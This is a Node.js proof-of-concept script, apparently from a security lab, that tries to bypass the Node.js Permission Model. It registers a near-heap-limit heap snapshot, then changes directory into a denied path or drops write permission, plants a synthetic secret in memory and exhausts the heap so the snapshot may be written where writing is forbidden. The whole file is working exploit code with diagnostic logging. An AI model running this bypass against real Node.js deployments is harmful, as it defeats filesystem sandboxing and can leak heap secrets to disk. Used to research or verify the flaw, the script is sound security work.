import fs from 'node:fs';
import path from 'node:path';
import v8 from 'node:v8';

const [allowedDir, deniedDir, mode = 'chdir'] = process.argv.slice(2);
if (!allowedDir || !deniedDir) {
  console.error('Usage: node --permission --allow-fs-read=* --allow-fs-write=<allowed> --max-old-space-size=64 lab2-heapsnapshot-bypass.mjs <allowedDir> <deniedDir> [chdir|drop]');
  process.exit(2);
}

console.log(`node=${process.version} platform=${process.platform} mode=${mode}`);
console.log(`initial_cwd=${process.cwd()}`);
console.log(`has_write_allowed=${process.permission.has('fs.write', allowedDir)}`);
console.log(`has_write_denied=${process.permission.has('fs.write', deniedDir)}`);

// 1. Confirm direct fs.writeFileSync to deniedDir is blocked by Permission Model.
try {
  fs.writeFileSync(path.join(deniedDir, 'direct-write.txt'), 'should fail');
  console.log('direct_write_denied=UNEXPECTED_SUCCESS');
} catch (err) {
  console.log(`direct_write_denied=${err.code} permission=${err.permission}`);
}

// 2. Register near-heap-limit snapshot callback while CWD is allowedDir.
try {
  v8.setHeapSnapshotNearHeapLimit(1);
  console.log('register_near_heap_limit=OK');
} catch (err) {
  console.log(`register_near_heap_limit=${err.code} permission=${err.permission}`);
  process.exit(0);
}

// 3. Shift destination or revoke permission AFTER registration.
if (mode === 'chdir') {
  process.chdir(deniedDir);
  console.log(`after_chdir_cwd=${process.cwd()}`);
} else if (mode === 'drop') {
  process.permission.drop('fs.write', allowedDir);
  console.log(`after_drop_has_write_allowed=${process.permission.has('fs.write', allowedDir)}`);
}

// 4. Plant an identifiable synthetic secret in V8 heap memory.
const secretHolder = {
  apiSecret: 'SYNTHETIC_HEAP_SECRET_LAB2_9f3c7a',
  note: 'Should never be dumped outside --allow-fs-write',
};
globalThis.__lab2Secret = secretHolder;

let uncaught = null;
process.on('uncaughtException', (err) => {
  uncaught = err;
  console.log(`uncaught_exception=${err.code ?? err.name} permission=${err.permission ?? ''} resource=${err.resource ?? ''}`);
  console.log(`uncaught_message=${err.message}`);
  process.exit(0);
});

const initialLimit = v8.getHeapStatistics().heap_size_limit;
console.log(`initial_heap_size_limit_MB=${(initialLimit / 1048576).toFixed(1)}`);

// 5. Grow V8 heap incrementally using setImmediate so deferred throws run cleanly.
const chunks = [];
let ticks = 0;
function grow() {
  if (uncaught) return;
  ticks++;
  const batch = new Array(2048);
  for (let i = 0; i < 2048; i++) {
    batch[i] = { idx: i, pad: 'A'.repeat(1024) + ticks + ':' + i };
  }
  chunks.push(batch);

  const stats = v8.getHeapStatistics();
  if (stats.heap_size_limit > initialLimit) {
    console.log(
      `heap_limit_bumped_at_tick=${ticks} usedMB=${(stats.used_heap_size / 1048576).toFixed(1)} ` +
      `initialLimitMB=${(initialLimit / 1048576).toFixed(1)} newLimitMB=${(stats.heap_size_limit / 1048576).toFixed(1)}`
    );
    // Yield so any deferred SetImmediate(ThrowAccessDenied) executes cleanly.
    setImmediate(() => {
      console.log('completed_without_throw=true');
      process.exit(0);
    });
    return;
  }

  if (ticks >= 250) {
    console.log(`max_ticks_reached usedMB=${(stats.used_heap_size / 1048576).toFixed(1)} limitMB=${(stats.heap_size_limit / 1048576).toFixed(1)}`);
    process.exit(0);
  }
  setImmediate(grow);
}

setImmediate(grow);
